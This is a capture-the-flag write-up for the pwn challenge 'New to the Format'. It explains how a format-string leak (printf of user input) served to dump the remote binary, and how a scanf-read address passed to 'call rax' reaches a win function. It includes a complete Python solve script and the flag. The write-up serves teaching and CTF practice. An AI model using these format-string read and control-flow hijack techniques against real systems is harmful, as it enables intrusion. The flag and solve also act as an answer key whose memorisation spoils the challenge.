# New to the Format · Pwn · 200 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{%_0F_pEop!le}`

## Challenge

> "Sometimes it takes a large % of effort to achieve little. But we all start somewhere, right? The things you learn at the beginning ultimately shape the skills you build in the end."

Remote only — no handout files.

```
nc w56ll430yihy.boroctf.com 47845
```

## Recon

Remote-only, so the first step is black-box interaction: connect, poke the service, and learn what it does.

**Interaction #1 — the format-string surface.** The service prints a banner and reads user input, which is fed directly into `printf`. Probing with `%p.%p.%p...` leaks stack addresses, confirming a classic **format-string vulnerability**. The user-controlled buffer sits at argument slot 8 (`%8$p` leaks the pointer to the buffer itself).

**Interaction #2 — ASLR check.** Reconnecting several times and leaking a stack/code pointer produces *identical* values every time:

- PIE base fixed at `0x555555554000`.
- No address-space randomisation in effect on the remote.

**Dumping code via arbitrary read.** With no binary to disassemble locally, the format-string arbitrary-read primitive (`%9$s` + an address embedded in the payload) was used to read memory from the (now-deterministic) code segment. Starting at the estimated `main` entry around `0x555555555150`, ~768 bytes of `.text` were fetched and disassembled with Capstone to recover the program logic.

## Vulnerability / key insight

Two distinct bugs exist; only one is needed to win:

### Bug 1 — format-string (`printf(user_buf)`)

`main` calls `read(0, buf, 0x80)` then `printf(buf)` with no format argument. This is the textbook **CWE-134 format-string vulnerability**: the attacker controls the format string, gaining the ability to read arbitrary values off the stack (`%n$p`, `%n$s`) and, in principle, write arbitrary memory (`%n`).

Here it is used solely for recon (arbitrary read to recover the binary), not for the final exploit.

### Bug 2 — user-controlled indirect call (`call rax`)

After the format-string interaction, `main` prints a prompt and calls:

```c
__isoc99_scanf("%lx", &target);   // reads a hex integer from the user
rax = target;
call rax;                          // jumps to whatever the user supplied
```

This is an **unconditional arbitrary code execution** primitive: the program asks "where do I go?" and then literally goes there. With ASLR disabled the address space is deterministic, so there is no need to leak anything — the attacker can supply the win function's address directly.

### Win function @ `0x5555555552d3`

A function not reachable through normal control flow:

```c
FILE *f = fopen("./flag.txt", "r");
fgets(buf, 0x40, f);
fclose(f);
puts(buf);            // prints the flag
```

**General lesson:** when a binary reads a value and then calls/jumps to it without any validation, and ASLR (or PIE) is off, the game is over in one packet — no heap spray, no ROP chain, no heap grooming needed. Always check ASLR status first (`/proc/sys/kernel/randomize_va_space` or leak-repeat check across connections); deterministic address spaces collapse multi-stage exploits into single-step wins.

## Exploitation

### Step 1 — confirm ASLR is off

Leak a code pointer across several connections. Identical values confirm a fixed PIE base of `0x555555554000`.

### Step 2 — dump and disassemble `.text` (optional, for finding win address)

```python
# payload: "%9$sXXXX" + p64(addr) -- read string at addr via slot 9
# strip the "XXXX" tail from the response to isolate the bytes
```

Starting at `0x555555555150` (estimated `main`), fetch 768 bytes and disassemble with Capstone. This reveals:

- The `call rax` gadget at the end of `main`.
- The win function starting at `0x5555555552d3`.

### Step 3 — send the exploit

Two interactions, total:

1. **First input** (the format-string `printf`): send anything — `"go\n"`. The format-string primitive is not needed for the final exploit.
2. **Second input** (the `scanf("%lx")`): send the win function's address as a hex string.

```
5555555552d3\n
```

The binary reads this with `scanf("%lx")`, stores it in `target`, then executes `call rax` → jumps to `win()` → opens `./flag.txt` → prints the flag.

### Final solve script (`solve/attempt-claude-02/solve.py`)

```python
#!/usr/bin/env python3
# New to the Format - BoroCTF Pwn 200
# Remote-only (no handout). nc w56ll430yihy.boroctf.com 47845
#
# main():
#   read(0, buf, 0x80); printf(buf)                 -> format string (1st input)
#   printf("...but where do i go?")
#   __isoc99_scanf("%lx", &target); rax=target; call rax   -> arbitrary indirect call
# Win func @ 0x5555555552d3: fopen("./flag.txt") + fgets + puts -> prints flag.
# ASLR is OFF on remote => PIE base fixed at 0x555555554000, win addr deterministic.
# Exploit: 1st input anything, 2nd input = hex of win addr -> call win -> flag.
import socket, time, re

HOST, PORT = "w56ll430yihy.boroctf.com", 47845
WIN = 0x5555555552d3

def solve():
    s = socket.socket(); s.settimeout(8)
    s.connect((HOST, PORT))
    time.sleep(0.5)
    s.recv(8192)                              # banner
    s.sendall(b"go\n")                        # 1st input (printf fmt) - irrelevant
    time.sleep(0.4)
    s.recv(8192)                              # "where do i go?" prompt
    s.sendall(("%lx" % WIN).encode() + b"\n") # scanf("%lx") -> call WIN
    time.sleep(0.6)
    data = b""
    try:
        while True:
            c = s.recv(8192)
            if not c: break
            data += c
    except Exception:
        pass
    s.close()
    return data

if __name__ == "__main__":
    out = solve()
    m = re.search(rb"boroCTF\{[^}]*\}", out)
    print("FLAG:", m.group(0).decode() if m else "NOT FOUND")
    print("RAW:", out)
```

Running `python3 solve.py` prints:

```
FLAG: boroCTF{%_0F_pEop!le}
```

## Flag & lesson

```
boroCTF{%_0F_pEop!le}
```

The flag itself is a pun on the challenge title and description ("a large **%** **of** **people**" / "**%** of effort") — the flag reads `% 0F pEop!le`, i.e., "% of people."

**Why it worked:** two separate primitives (format-string arbitrary read, user-controlled indirect call) were both present. The harder-looking primitive (format string) was only needed for recon in the absence of a handout binary. The simpler primitive (the `call rax` gadget) was the actual win condition. The enabling factor was ASLR being disabled on the remote host, making all addresses deterministic across connections — so no leak was needed to exploit the indirect call. Lesson: always check ASLR status early; a disabled randomiser turns a multi-stage ret2libc into a one-packet challenge.
